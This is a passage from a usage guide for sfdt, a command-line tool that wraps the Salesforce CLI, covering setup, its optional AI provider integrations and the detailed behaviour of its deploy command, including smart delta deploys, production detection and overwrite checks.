# SFDT Usage Guide

This guide covers every sfdt command in depth: what it does, when to use it, all available options, and practical examples. It assumes you have already installed sfdt and run `sfdt init`. If not, start with the [Quick Start in README.md](../README.md#quick-start).

---

## Table of Contents

1. [How sfdt works](#how-sfdt-works)
2. [First-time setup: `sfdt init`](#first-time-setup-sfdt-init)
3. [AI features](#ai-features)
4. [Core deployment workflow](#core-deployment-workflow)
5. [Commands: Deployment](#commands-deployment)
   - [sfdt deploy](#sfdt-deploy)
   - [sfdt preflight](#sfdt-preflight)
   - [sfdt rollback](#sfdt-rollback)
   - [sfdt smoke](#sfdt-smoke)
6. [Commands: Testing and Quality](#commands-testing-and-quality)
   - [sfdt test](#sfdt-test)
   - [sfdt agent-test](#sfdt-agent-test)
   - [sfdt apex](#sfdt-apex)
   - [sfdt quality](#sfdt-quality)
   - [sfdt flow](#sfdt-flow)
7. [Commands: Metadata and Source Control](#commands-metadata-and-source-control)
   - [sfdt manifest](#sfdt-manifest)
   - [sfdt pull](#sfdt-pull)
   - [sfdt drift](#sfdt-drift)
   - [sfdt compare](#sfdt-compare)
   - [sfdt soql](#sfdt-soql)
8. [Commands: Release Management](#commands-release-management)
   - [sfdt release](#sfdt-release)
   - [sfdt changelog](#sfdt-changelog)
9. [Commands: AI Intelligence](#commands-ai-intelligence)
   - [sfdt explain](#sfdt-explain)
   - [sfdt review](#sfdt-review)
   - [sfdt pr-description](#sfdt-pr-description)
   - [sfdt ai](#sfdt-ai)
10. [Commands: Operations](#commands-operations)
    - [sfdt config](#sfdt-config)
    - [sfdt notify](#sfdt-notify)
    - [sfdt ui](#sfdt-ui)
    - [sfdt mcp start](#sfdt-mcp-start)
    - [sfdt update](#sfdt-update)
    - [sfdt completion](#sfdt-completion)
    - [sfdt skills export](#sfdt-skills-export)
11. [Commands: Org Health & Operations](#commands-org-health--operations)
    - [sfdt audit](#sfdt-audit)
    - [sfdt monitor](#sfdt-monitor)
    - [sfdt dependencies](#sfdt-dependencies)
    - [sfdt coverage](#sfdt-coverage)
    - [sfdt docs](#sfdt-docs)
    - [sfdt data](#sfdt-data)
    - [sfdt scratch](#sfdt-scratch)
12. [Commands: CI/CD & Release Automation](#commands-cicd--release-automation)
    - [sfdt ci init](#sfdt-ci-init)
    - [sfdt ci doctor](#sfdt-ci-doctor)
    - [sfdt ci describe](#sfdt-ci-describe)
    - [sfdt pr comment](#sfdt-pr-comment)
    - [sfdt retrofit](#sfdt-retrofit)
13. [Web Dashboard](#web-dashboard)
14. [Drift vs Compare: choosing the right tool](#drift-vs-compare-choosing-the-right-tool)
15. [Common workflows](#common-workflows)
16. [CI/CD integration](#cicd-integration)

---

## How sfdt works

sfdt is a Node.js CLI that wraps a set of shell scripts which drive the Salesforce CLI (`sf`). Configuration lives in a `.sfdt/` directory at your project root. Every command reads this configuration and exposes it to shell scripts via `SFDT_*` environment variables.

sfdt requires **no project-specific hardcoding** — the same tool works across any Salesforce DX project by reading `.sfdt/config.json`.

---

## First-time setup: `sfdt init`

Run `sfdt init` once from your Salesforce DX project root. It walks you through an interactive setup and creates the `.sfdt/` configuration directory.

```bash
cd my-sf-project
sfdt init                      # asks
sfdt init --org uat            # asks only the rest; without a terminal, takes defaults for it
sfdt init --yes                # asks nothing: the target-org of sf, and defaults
```

**What it asks:**

| Prompt | Description |
|---|---|
| Project name | Display name used in logs and notifications |
| Default org | One of the orgs `sf` is signed in to, with the target-org of `sf` preselected, or an alias you type. When `sf` lists no org, you type the alias. |
| Code coverage threshold | Minimum Apex test coverage percentage (default: 75) |
| Enable AI features | Whether to enable AI-powered commands |
| AI provider | `claude`, `gemini`, or `openai` (if AI is enabled) |
| Release notes directory | Where AI-generated release notes are written (default: `release-notes/`) |

**Options** (a question a flag answers is not asked):

| Option | Description |
|---|---|
| `--org <alias>` | Default org alias |
| `--project-name <name>` | Project name (default: the name in `sfdx-project.json`) |
| `--coverage-threshold <percent>` | Coverage threshold, 0-100 (default: 75) |
| `--ai-provider <provider>` | Enable AI features with `claude`, `gemini` or `openai` |
| `--no-ai` | Disable AI features |
| `--release-notes-dir <dir>` | Release notes directory (default: `release-notes`) |
| `--yes` | Ask nothing. Without `--org` it takes the target-org of `sf`, and stops when there is none. |
| `--force` | Overwrite an existing `.sfdt/` configuration without asking |

**Without a terminal** (CI, an agent, `SFDT_NON_INTERACTIVE=true`) `sfdt init` needs `--org` or `--yes`; otherwise it stops and names them. An existing `.sfdt/` is left as it is unless you pass `--force`. With more than one package directory it uses the `subpath` manifest layout, the default of that question.

**What it creates:**

```
.sfdt/
  config.json          # Core settings: org, AI provider, coverage threshold, feature flags
  environments.json    # Named environments and org aliases
  pull-config.json     # Metadata types to pull from org
  test-config.json     # Test classes, coverage threshold, test level
```

`sfdt init` also scans your `packageDirectories` for Apex test classes (`*Test.cls`) and production classes to populate `test-config.json` automatically.

**After init:** Add `.sfdt/*.local.json` to your `.gitignore` to avoid committing environment-specific
overrides, and `.sfdt/prompts.json` so your AI prompt overrides do not travel to whoever clones the repo.

---

## AI features

sfdt has optional AI integration that powers several commands: `test` (failure analysis), `quality` (fix plans), `manifest` (dependency cleanup), `explain` (log analysis), `review` (code review), `pr-description`, `release` (release notes), and `changelog generate`.

All AI commands degrade gracefully when AI is disabled or unavailable — heuristic fallbacks run where applicable, and other commands simply skip the AI step.

### Enabling AI

Set in `.sfdt/config.json`:

```json
{
  "features": { "ai": true },
  "ai": { "provider": "claude" }
}
```

### Provider: Claude

Requires the [Claude Code CLI](https://www.npmjs.com/package/@anthropic-ai/claude-code):

```bash
npm install -g @anthropic-ai/claude-code
```

Claude runs interactively — it can read your repository files directly using tools (`Read`, `Grep`, `Glob`, `Bash`). This gives it full project context for code review, failure analysis, and manifest cleanup.

No API key is needed in sfdt config. Claude Code handles its own authentication.

sfdt starts Claude with `--setting-sources user`: your own Claude Code settings apply, but the project's settings, hooks, `.mcp.json` and `CLAUDE.md` are not loaded, so a cloned repository cannot run commands through them. If Claude reports an unknown option, update Claude Code.

### Provider: Gemini

Requires the Gemini CLI, version 0.40.0 or later:

```bash
npm install -g @google/gemini-cli
```

Configure:

```json
{
  "ai": { "provider": "gemini", "model": "" }
}
```

Authentication and model selection are handled by the Gemini CLI.

sfdt needs Gemini CLI 0.40.0 or later and refuses an older one. Older versions run the hooks and MCP servers in a project's `.gemini/settings.json` without asking.

From 0.40.0, Gemini CLI does not run in a folder you have not trusted. To trust a project, start `gemini` in it once and accept the prompt. If you turned [Trusted Folders](https://github.com/google-gemini/gemini-cli/blob/main/docs/cli/trusted-folders.md) off (`security.folderTrust.enabled: false`), a project's hooks still run: turn it back on before you run sfdt AI commands in a repository you did not write.

### Provider: OpenAI

Requires the Codex CLI:

```bash
npm install -g @openai/codex
```

```json
{
  "ai": { "provider": "openai", "model": "" }
}
```

Authentication and model selection are handled by the Codex CLI.

sfdt runs `codex exec` in the read-only sandbox: it prints one answer when it is complete and does not open a chat. For that run sfdt marks the project as untrusted, also when you trust it in Codex, so the MCP servers and other settings in the project's `.codex/` folder are not loaded. Your own Codex settings and MCP servers still apply.

### Disabling AI

```json
{ "features": { "ai": false } }
```

All AI steps are skipped. Commands that are AI-only (like `review` and `pr-description`) exit with an error explaining how to enable it.

---

## Core deployment workflow

The standard sfdt deployment cycle is:

```
sfdt preflight          # validate the branch is ready
sfdt test               # run Apex tests
sfdt manifest           # generate package.xml from git diff
sfdt deploy             # deploy to target org
sfdt smoke              # post-deploy verification
sfdt changelog generate # update CHANGELOG.md
sfdt notify deploy-success
```

`sfdt deploy` automatically runs preflight before deploying unless `--skip-preflight` is passed.

---

## Commands: Deployment

### sfdt deploy

Deploys metadata to a Salesforce org using the configured deployment script. By default, preflight runs automatically before the deploy starts.

```bash
sfdt deploy
sfdt deploy --skip-preflight
sfdt deploy --source-dir force-app/feature-a   # deploy a folder directly (no manifest)
sfdt deploy --org staging                      # deploy to staging, whatever defaultOrg is
```

**Options:**

| Option | Description |
|---|---|
| `--skip-preflight` | Skip the preflight validation step and go straight to deployment |
| `--dry-run` | Show what would be executed without making changes |
| `--org <alias>` | The org to deploy to (see "Which org" below) |
| `--source-dir <path>` | Deploy a source directory directly instead of a manifest (relative to project root). Bypasses manifest selection and deploys the folder with `sf project deploy start --source-dir`. |
| `--tag` | Tag the release in git (`v<version>`) after a successful deploy. In an interactive terminal this pre-selects "tag after deployment" (skipping the prompt); in non-interactive/CI runs the tag is created and pushed automatically. Standard manifest deploy only — ignored (with a warning) under `--smart` and `--source-dir`. |
| `--create-pr` | Create a pull request from the current branch to the default branch (`defaultBranch` config, default `main`) via the `gh` CLI after a successful deploy. Works in interactive and non-interactive runs. Standard manifest deploy only — ignored (with a warning) under `--smart` and `--source-dir`. |
| `--notify` | Send the deploy success/failure notification through `sfdt notify`. Works in interactive and non-interactive runs. Standard manifest deploy only — ignored (with a warning) under `--smart` and `--source-dir`. |
| `--json` | Run without prompts and print one JSON envelope on stdout; the progress lines go to stderr. `result` holds `org`, `operation` (`deploy`, `validate` with `SFDT_DRY_RUN=true`, `quick-deploy` with `SFDT_VALIDATION_JOB_ID`), `validated`, `deployed`, `jobId` and `output`, the text of the run. A failed run is an error envelope with the same fields in `data`; there `deployed` is `null`, because the run can fail after the deployment itself. With `--json`, `--org` is the org that is deployed to. Not with `--dry-run`. For `--smart --json` see [below](#sfdt-deploy---smart). |

**What happens:**

1. Preflight runs (`new/preflight.sh`) unless `--skip-preflight` is set. If preflight fails, the deploy is aborted.
2. The deployment script runs (`core/deployment-assistant.sh`). The interactive picker offers any `.xml` manifest found in your manifest directory (`manifestDir`, default `manifest/release/`) — generated `rl-*-package.xml` releases are listed first, but plain `package.xml` files and `preview-package.xml` work too. Companion `*-destructiveChanges.xml` files and the `deploy/`/`deployed/` subfolders are excluded.
3. Output is streamed directly to your terminal with full TTY passthrough (spinner, colors, interactive prompts from the script).

**Which org:** `--org <alias>` names the org for the standard manifest deploy, `--source-dir` and `--smart`, and wins over everything that follows. Without `--org`, the standard manifest deploy and `--source-dir` use an exported `SFDT_TARGET_ORG` when it is set and not empty. `--smart` does not read `SFDT_TARGET_ORG`: without `--org` it uses `defaultOrg`. With neither `--org` nor `SFDT_TARGET_ORG`, `--source-dir` and a standard deploy that is not interactive (stdin is not a terminal) use `defaultOrg`, and the standard deploy in an interactive terminal asks which org to use. With an org named by `--org` or `SFDT_TARGET_ORG`, the interactive standard deploy skips that question. Named or chosen, it checks that the org is signed in (`sf org display`) and stops with `Cannot connect to org: <alias>` if it is not; it never switches to another org. Before it deploys it prints `You are about to deploy to: <org>` and asks `Are you sure?`.

Use `--source-dir` for targeted deploys of a single package directory without generating a manifest first — useful during development or when you want to deploy exactly what's in a folder.

**Production orgs.** The deploy script asks the target org whether it is a sandbox (`sf data query` for `Organization.IsSandbox`). Only an org that answers `true` (a sandbox or a scratch org) is handled as a sandbox. Every other org is handled as production: one that answers `false` (production, and also a Developer Edition org), and one whose answer fails, is empty or does not come within 30 seconds; for that one the script prints `Could not tell whether <org> is a sandbox (<reason>). Treating it as production.` on standard error. For production the interactive menu prints `WARNING: This is a PRODUCTION org!` when the org is chosen, offers no `Skip Tests (No Apex deployments)` entry in the test level menu, and prints `THIS IS A PRODUCTION ORG!` above `Are you sure? (y/n)`; only `y` or `Y` deploys. A non-interactive run (CI, the dashboard, the MCP tools) prints `Production environment detected`, and `THIS IS A PRODUCTION ORG!` above the deploy or quick deploy; it asks nothing, and deploys with the test level it was given (`SFDT_TEST_LEVEL`, default `RunLocalTests`). A dry run (`SFDT_DRY_RUN`), which only validates, prints the first of the two lines alone. A `--source-dir` deploy does not ask the org.

`SFDT_DRY_RUN=true` in the environment (the MCP `sfdt_validate` tool and the dashboard's validate set it) means `sfdt deploy` deploys nothing. The non-interactive manifest flow and `--source-dir` run `sf project deploy validate` instead (and `sfdt deploy` reports "Validation completed"); `--smart` validates as with `--dry-run`; the interactive menu refuses to run. `1` and `yes` count as `true`, `0` and `no` as `false`, in any letter case. Any other value (a typo such as `ture`) stops `sfdt deploy` with a message before preflight, a script or `sf` runs, so it can never be read as "deploy". Only `sfdt deploy` (with the deployment assistant script, which the deploy step of `sfdt release` also runs) reads this variable; `sfdt rollback`, for one, does not. See [ENV-VARS](./ENV-VARS.md).

#### sfdt deploy --smart

Smart delta deploy. `sfdt deploy --smart` computes a git delta (reusing the same manifest engine as `sfdt manifest`), applies `package-no-overwrite.xml` protection, auto-selects the minimal safe test level (`NoTestRun` / `RunSpecifiedTests` / `RunLocalTests` — never downgraded in production), and runs a self-contained, non-interactive `sf project deploy validate|start`. With `--dry-run`, a delta that needs no tests (`NoTestRun`) is checked with `sf project deploy start --dry-run --test-level NoTestRun`, because `sf project deploy validate` does not accept `NoTestRun`; every other test level uses `sf project deploy validate`. When `RunSpecifiedTests` is chosen, the selection is widened by the Spring '26 `@IsTest` annotations: test classes whose `@IsTest(testFor='Type:Name')` targets a changed component, and every `@IsTest(critical=true)` class, are included automatically (sources are comment/string-sanitized before scanning, so commented-out annotations don't count). Unlike the interactive deploy path, it has no archive/commit side effects.

If a changed file has no metadata type, `--smart` stops before any deploy with exit code 1 and lists the files (see [sfdt manifest](#sfdt-manifest), "Files with no metadata type"). The delta covers every package directory of `sfdx-project.json`, not only the default one (see [sfdt manifest](#sfdt-manifest), "Which folders are compared").

```bash
sfdt deploy --smart                              # validate the delta against the default org
sfdt deploy --smart --prod                       # deploy to production (forces RunLocalTests minimum)
sfdt deploy --smart --delta-base origin/main --delta-head HEAD
sfdt deploy --smart --pr-comment                 # decorate the current PR with the delta + outcome
sfdt deploy --smart --ai-fix                     # analyse failures with the editable deploy-error prompt
```

**Options:**

| Option | Description |
|---|---|
| `--smart` | Compute a git delta and run a self-contained validate/deploy |
| `--delta-base <ref>` | Git ref to diff from (the base of the delta) |
| `--delta-head <ref>` | Git ref to diff to (the head of the delta) |
| `--prod` | Treat the target as production: never downgrade the test level |
| `--pr-comment` | Decorate the current PR with the computed delta and the deploy outcome, on GitHub, GitLab, Azure DevOps or Bitbucket (see [`sfdt pr comment`](#sfdt-pr-comment) for the token each host needs). It is one comment, updated on every run (the sticky `deploy` comment), not a new comment per run. A failed comment never fails the deploy |
| `--ai-fix` | On failure, analyse the deploy errors via the editable `deploy-error` prompt |
| `--agent` | Run a non-interactive AI session for the deploy |
| `--overwrite-guard <mode>` | `off`, `warn` or `block`: what to do when the org copy of a delta member changed since the last recorded sync (overrides `deployment.smart.overwriteGuard`; default `warn`) |
| `--publish-agents` | After a successful deploy, publish each changed draft `AiAuthoringBundle` (see [Agent metadata](#sfdt-deploy---smart) below) |
| `--activate-agents` | After a successful deploy, activate the highest version deployed or published for each agent of the delta |
| `--json` | Print the outcome as one sf-style JSON envelope on stdout (progress lines go to stderr): `validation`, `ok`, `org`, `production`, `base`, `head`, `noChanges`, `addCount`, `delCount`, `overwriteProtected`, `unmapped`, `notDeleted` (the removed components that are not deleted, each with its reason; see [sfdt manifest](#sfdt-manifest)), `testLevel`, `tests`, `testReason`, `sfCommand`, `jobId`, `sfStatus`, `failure`, for a run that reads its [deploy advisories](#deploy-advisories) also `salesforceOk`, `advisoryGate` (`null` unless the gate failed) and `advisories` (`code` and `message` of each, `null` when they could not be read), `details` (`null` when `sf` did not run or printed no JSON object on stdout; else what `sf`'s JSON reported, each text exactly as `sf` sent it but for the two derived ones named here, and `null` for a text `sf` did not send, sent empty or sent as white space only (in four places the entry is left out instead, see the third point under [control characters](#control-characters-in-what-sf-reports)): `errorMessage`, `files` (every file that did not fail, none left out: `state` (`null` when `sf` sent none), `type`, `name`, and `path`), `componentFailures` (`type`, `name`, `problem`, `problemType`, `line`, `column`; when `sf` sent no failure in `details.componentFailures` the failures are read from its failed `files`, and then `problem` is derived from `sf`'s `error` as that third point says, and `error` holds that text as sent), `testFailures` (`name` is derived, the class and the method joined by a dot, the one of the two `sf` sent when it sent only one, `null` when it sent neither; `className`, `methodName`, `message` and `stackTrace` are as sent), `coverageWarnings`, `tests`, `operations`, `notifications`, `extensions`, `warnings`, `actions`, `deployUrl`), `report` (the lines sfdt prints for them, on stderr in a `--json` run, each as its `text` with its `level`; these and `failure` are cleaned text, see [control characters](#control-characters-in-what-sf-reports)) and `quickDeploy` (`eligible`, `reason`, `args`, `command`), and for a delta with agent metadata `agents` (see "Agent metadata" below). A run in which the `sf` call failed is an error envelope with the same object in `data`. A run that fails before `sf` runs carries less: a failed preflight script gives `data` with only `ok`, `org` and `failure`, and an error thrown on the way (no org, a failed git command) gives an error envelope without `data`. A validation exits with the same code as without `--json` (unless `--json` itself is refused, for the missing `--agent` named at the end of this entry). A real deploy can differ: unless `sf` exited with 2 or had started a deploy job (a job that Salesforce rejects is 1), sfdt exits with 3 when the error text of the failed `sf` call matches one of its connection or sign-in patterns, and that text holds `sf`'s output only where sfdt captured it (with `--json` or `--ai-fix`), so the same failure can exit with 1 without them. The envelope's own `warnings` carries the warning that `--tag` and `--create-pr` are ignored with `--smart` (when either was passed), the lines about advisories that could not be read without a gate or a job that has not finished, and the line `The AI step of --ai-fix failed (...)` when the AI step threw an error, and the reason when the AI run of the explanation or of `--ai-deps` failed, gave no answer or was cut off (a failed AI run in the write loop, and an AI CLI that is not installed, add nothing to `warnings`; see the last point under [control characters](#control-characters-in-what-sf-reports)). Only with `--smart`; with `--ai-fix` or `--ai-deps` it needs `--agent`, so the AI runs without a terminal and stdout keeps only the envelope |

**Overwrite guard.** Salesforce's own conflict detection only works on orgs that allow source
tracking, and production orgs never do, so a delta deploy can silently replace a change an admin
made in the org. Before deploying, the smart path lists each changed and deleted member in the
target org (`sf org list metadata`, read-only) and compares its last-modified date and user with
the last recorded sync for that org:

- **changed**: the org copy was modified after the last recorded sync (or by a different user), or
  the member has a recorded sync but the org no longer lists it (deleted or renamed in the org);
- **unverified**: it cannot tell — no recorded sync, no date from the org, a type the org cannot
  list, a folder, a listing that came back empty or did not answer in time (each
  `sf org list metadata` call is stopped after 120 seconds, and after one call times out the
  remaining types are not listed), a record that cannot be read, a member missing from a
  listing that is not known to be complete, or project source that cannot be read or does not
  hold the member (see below);
- **not in the org**: the member is missing from a complete listing of its type and has no
  recorded sync, so it deploys as new. When that member is a custom object, its fields, record types
  and other children without a recorded sync are not in the org either.

Only some listings count as complete. A missing member is "not in the org" only for these types:
`ApexClass`, `ApexComponent`, `ApexPage`, `ApexTrigger`, `AuraDefinitionBundle`, `CustomMetadata`,
`ExternalServiceRegistration`, `Flow`, `GlobalValueSet`, `LightningComponentBundle`, `PermissionSet`,
`StaticResource`, reports, dashboards, documents and email templates within their folder, custom
objects (`__c`, `__mdt`, `__e`, `__b`, `__x`) and custom fields (`Object.Field__c`). For every other
type — standard fields and standard objects, child types such as `RecordType` or `ValidationRule`,
and types with built-in members such as `Layout` or `Profile` — a member the org does not list is
unverified. So is a member the org lists only under a namespace of its own (`ns__Util` for `Util`).

The check also covers what the deploy takes along without naming it. With an object in the delta,
`sf` deploys the fields, record types, validation rules and other children the project holds for
that object, and with `CustomLabels` every label in the file. Which ones those are is not guessed
from folder names: the check asks Salesforce's own library (`@salesforce/source-deploy-retrieve`,
the one behind `sf project deploy start`) to read the package directories of the working tree for
the members of the delta, with the project's `.forceignore`. A child in a subfolder, directly in the
object's folder, behind a symlink or in another package directory is found the way a deploy finds
it, and each one is compared too (a labels file is compared label by label) and recorded after the
deploy. A file `.forceignore` leaves out of a deploy is not compared and not recorded. The library is
the version sfdt ships with, which can differ from the one in your Salesforce CLI. A part that `sf`
sends only inside its parent, such as the files of a permission set split up with the
`decomposePermissionSet` source behavior option, is not a member of its own: the parent is compared.

A member of the delta that the library does not find in the project (the file is not in the working
tree, or `.forceignore` leaves it out) is unverified and is not recorded, since the deploy would not
carry it. When the library cannot read the source at all, for example a package directory that does
not exist or a metadata file without its source file anywhere in the project, every member of the
delta is unverified; `sf` reads the source the same way, so expect the deploy itself to fail there.
An object or a labels file whose children cannot be read in full is unverified too, also when
another package directory holds a readable copy of it.

In `block` mode, expect an object with standard fields or with children that have no recorded sync
to stop. Always unverified, even when their own date matches: the deletion of an object, and types
such as `Workflow` and `Bot`, whose members the check does not compare.

`warn` (the default) prints the changed and unverified members and deploys. `block` stops before
the deploy when any member is changed or unverified, and deploys nothing; re-run with
`--overwrite-guard warn` once you have reviewed or retrieved the org changes. A validate-only run
(`--dry-run`, or `SFDT_DRY_RUN=true`) reports but is never stopped, because it writes nothing, and it
records no sync. `off` skips the check. With `--json`, a stopped deploy is an error envelope with
exit code 1 and `data.failure`; the members are listed on stderr. `sfdt retrofit` deploys through the
same path, so the guard runs there too (see [sfdt retrofit](#sfdt-retrofit)).

The record of the last sync is the per-org cache in `.sfdt/cache/<org>.db`. A smart deploy and both ways of a pull write it:

- A successful smart deploy that ran with the guard in `warn` or `block` records the date and user
  the org reports for each member it deployed, children included, and forgets the members it
  deleted. A deploy with the guard `off` reads nothing from the org and records nothing: the next
  guarded deploy of the same members reports your own deploy as a change in the org (or, where
  there was no record yet, as unverified).
- `sfdt pull` with the org's source tracking records the date and user the org reports for each
  component it retrieved, and forgets a component the org deleted or reported no date for.
- `sfdt pull` with the cache records the date of each member it retrieved from the default org, for the types it
  lists: those the org names as metadata types, or `pullConfig.metadataTypes` when that is set. An
  object is among them; its fields, record types and other children, and single labels, are not
  unless `pullConfig.metadataTypes` names their types. After a pull alone, a `block` deploy of an
  existing field therefore still stops with "no recorded sync". A child that is already in the
  org gets its record from the first guarded deploy that carries it, which has to run in `warn`.

A deployed member whose date it cannot read back is kept without a date, so the next deploy reports
it as unverified (or as changed if the org no longer lists it) until a pull or a deploy records it.
A fresh checkout, such as a CI runner, has no record, so every member that exists in the org shows
as unverified there. After a sandbox refresh, expect changed members until a pull (for the types it
lists) or a guarded deploy in `warn` records them again.
The guard never retrieves, deploys or deletes anything itself. It compares once, right before the
deploy: a change made in the org while the deploy starts, or between the deploy and the moment its
dates are read back, is not seen.

**Agent metadata (API 68).** When the delta adds or changes an `AiAgentDefinition`, an
`AiAgentDefinitionVersion` or an `AiAuthoringBundle`, the smart path checks it before `sf` deploys or
validates. A delta without these types is not checked, and the org is not asked anything for it. The
checks read the project's files the way the deploy does, and ask the target org for its API version
(`sf org display`), for the agents of the delta with their versions (`BotDefinition`) and for the
agent users (`User`). Each problem names the component, the rule and a fix:

| Rule | Problem |
|---|---|
| `manifest-api-version`, `org-api-version` | A definition or a version in a manifest, or for an org, below API 68.0 |
| `definition-needs-version` | A definition of an agent that is not in the org, without one of its versions |
| `version-needs-definition` | A version of an agent that is not in the org, without its definition |
| `script-needs-bundle` | A version with `isScriptCompatibleAgent` of an agent that is not in the org, without the bundle whose `<target>` names it. Salesforce refuses that only for a new agent: when the agent is in the org it is no problem, and a warning when the org does not have that version either, because the version then arrives without its Agent Script source |
| `bundle-needs-version` | A bundle with a `<target>` whose version is neither in the delta nor in the org |
| `draft-bundle-with-new-agent` | A bundle without a `<target>` (a draft) together with the definition of an agent that is not in the org |
| `active-version` | A version that is active in the org |
| `legacy-mix` | A `Bot` or `BotVersion` of an agent whose definition or version is in the same delta |
| `agent-user` | `botUser` of a definition, or `default_agent_user` of a bundle, is not an active user of the org. Salesforce accepts such a deploy, and the agent then has no user and cannot be activated |
| `replacement` | A replacement of `sfdx-project.json` cannot be applied to a file of the agent, for example because its environment variable is not set |

The agent user is compared after the `replacements` of `sfdx-project.json`, which sfdt applies with the
Salesforce library it ships with. So a replacement that puts the target org's agent user in place
passes. An `EinsteinServiceAgent` definition without a `botUser` is a warning. In a bundle the user is
read from the `default_agent_user` line of the `config:` block of its `.agent` file, also with a `#`
comment behind it or behind `config:`, a comment line inside the block, or a space before the colon. A `default_agent_user` line that sfdt cannot read (single quotes, for example) is listed as
not checked.

`deployment.smart.agentChecks` in `.sfdt/config.json` sets what a problem does: `block` (the default)
stops with exit code 1 before anything is deployed or validated, also for `--dry-run`; `warn` lists the
problems and goes on; `off` skips the checks. A question the org did not answer is listed as not
checked and does not stop the run; so are the rules that need the org for an agent with a namespace
prefix, which sfdt does not look up, a member of the delta that sfdt does not find in the project's
package directories, and bundles without a definition or a version in a manifest below API 68.0, which
sfdt does not check. The deletion of an agent is left alone.

```bash
sfdt deploy --smart --activate-agents                    # deploy, then activate the highest deployed version
sfdt deploy --smart --publish-agents --activate-agents   # also publish changed draft bundles
```

`--publish-agents` and `--activate-agents` run after a real deploy that succeeded, and need `--smart`
(without it sfdt stops with exit code 2 before anything runs). With `--dry-run` sfdt says what it
would publish and activate. When the [advisory gate](#deploy-advisories) fails a deploy that Salesforce
completed, nothing is published or activated, and one line says so and that the metadata is in the org.

- `--publish-agents` runs `sf agent publish authoring-bundle --skip-retrieve` for each changed draft
  bundle. A publish creates a new version of the agent, also when nothing changed. A draft is not
  published when the delta holds a version or a committed bundle of the same agent. `sf` reads the
  file as it is, without the `replacements`, and rewrites the bundle's `-meta.xml` for a moment while
  it publishes; sfdt warns when the `default_agent_user` in the file is not an active user of the org.
- `--activate-agents` runs `sf agent activate` for each agent of the delta, with the highest version
  that was deployed, or the version a publish of this run created. sfdt reads that number from the
  org; when the org shows no new version, or more than one (another publish of the same agent in the
  meantime), it does not activate and the run fails.
- When a publish or an activation fails, the exit code is 1, the message says that the metadata was
  deployed, and the steps after it are not attempted. sfdt does not run a failed publish again. When
  `sf agent publish` ends with exit code 0 and an answer sfdt cannot read, the bundle may have been
  published: the run fails the same way, the status is `unknown`, and the message says to check the
  agent's versions in the org before running again, since each publish adds a version.
- After a failed publish or activation `logs/deploy-summary-latest.json` has `ok: false`,
  `salesforceOk: true` and `agentRelease` (the `failure` and the steps `notAttempted`), `--notify` sends
  `deploy-failure` with the failure, and the PR comment is headed `completed, agent release failed` and
  says that the metadata is in the org and what was not published or activated.

With `--json` the outcome carries `agents`: `checks` (`mode`, `blocked`, `problems`, `warnings` and
`notChecked`, each entry with `rule`, `component`, `message` and for a problem `fix`; `null` with
`off`), `published` (`bundle`, `agent`, `version`, `status`) and `activated` (`agent`, `version`,
`status`). A `status` is `planned` (dry run), `published` or `activated`, `skipped`, `failed`,
`unknown` (a publish whose answer could not be read) or `not-attempted`, with a `reason` where there is
one. `sfdt retrofit` deploys through the same path, so
the checks run there too. To get an agent out of an org, see `--agent` of [sfdt pull](#sfdt-pull).

A validation (`--dry-run`, or `SFDT_DRY_RUN=true`) runs `sf` with `--json` and reads the job id from its result (`result.id`, or else `data.deployId`, where a failed `sf project deploy validate` puts it), not from the lines `sf` prints. After a validation against production that passed with tests and returned a job id, sfdt prints the job id and the command that deploys that validated job without running its tests again:

```text
  Validation job: 0Af...
  To deploy this validated job without running its tests again: sf project deploy quick --job-id 0Af... --target-org prod
```

No command is offered for a sandbox (the CLI's help says not to quick-deploy to sandboxes, which run no tests on deploy by default) or for a `NoTestRun` check, which runs `sf project deploy start --dry-run` and cannot be quick-deployed. The job id is valid for 10 days from the start of the validation.

**Production or sandbox.** `--smart` asks the target org whether it is a sandbox (`sf data query` for `Organization.IsSandbox`; `sf org display` does not report it). An org that answers `true` (a sandbox or a scratch org) gets the test level of the delta: `NoTestRun` when no Apex class, Apex trigger or flow was added or changed, `RunSpecifiedTests` when only Apex test classes were, `RunLocalTests` otherwise (`RunRelevantTests` with `deployment.smart.useRelevantTests` and a `sourceApiVersion` of 66 or higher). A deletion does not count: a delta that only deletes an Apex class gets `NoTestRun`. The three types are the default of `deployment.smart.impactingTypes`. Every other org counts as production and gets `RunLocalTests`, `[PRODUCTION]` in the header and `production: true` in `--json`: an org that answers `false` (production, and also a Developer Edition org), and an org whose answer fails, is empty or does not come within 30 seconds; for that one the run prints `Could not tell whether "<org>" is a sandbox (<reason>). Treating it as production.` on standard error (with `--json` too: standard output stays the one envelope). `--prod` and `deployment.smart.assumeProd` say production without asking the org; `deployment.smart.downgradeTestsOnNonProd: false` keeps `RunLocalTests` for every org.

**What a smart validation shows.** Because `sf` runs with `--json` (both `sf project deploy validate` and, for a `NoTestRun` check, `sf project deploy start --dry-run`), `sf` prints none of its own tables. sfdt reads its JSON and prints these parts of it, as plain lines:

| Shown | From the `sf` JSON |
|---|---|
| **Validated Source**: each file `sf` validated, one line each with its state (`Created`, `Changed`, `Unchanged`; `Unknown` for a file `sf` sent without a state), type, name and path. Not listed when `sf` reports the status `Failed` (when it reports no status: when the `sf` call failed), as in `sf`'s own output | the `result.files` whose `state` is not `Failed` or `Deleted` (a missing `state` is neither) |
| **Deleted Source**: each deleted file, one line each with its type, name and path. Listed after a failed job too, as in `sf`'s own output | the `result.files` whose `state` is `Deleted` |
| Each component failure: type, name, problem, `line:column` when given | `result.details.componentFailures` (else the failed `result.files`) |
| Each test failure: `Class.method`, message, stack trace | `result.details.runTestResult.failures` |
| Coverage warnings, each behind `sf coverage warning: ` | `result.details.runTestResult.codeCoverageWarnings` |
| `sf`'s message and error message after a failure, line by line, each starting behind `sf: ` | `message`, and `result.errorMessage` |
| The test summary (passing, failing, total, and the time when `sf` sent one that is not 0), when `sf` reported `runTestsEnabled: true` or a test total above 0 | `result.numberTests*`, `runTestResult.totalTime` |
| Pre- and post-deploy operations: provider, operation, status, and each note once | `result.transportOperations` |
| Notifications: code and message | `result.notifications` |
| Deploy extensions: type and status, and the message of a failed one | `result.deployExtensionResults` |
| `sf`'s warnings, each behind `sf warning: `, and its suggestions, each behind `Try this: ` (an unknown org alias, for example) | `warnings`, `actions` |
| The deploy URL | `result.deployUrl` |

A list is never cut, on the terminal or in the envelope: each list that is printed is printed whole, and `details.files` carries every file that did not fail. An absolute path is printed relative to the folder the command runs in, as `sf` prints it (a relative path, or the path of that folder itself, is not made relative); the envelope's `details.files` keeps each path as `sf` sent it. A deleted file is listed once, under **Deleted Source**; `sf` lists it in both of its tables.

What it does not show:

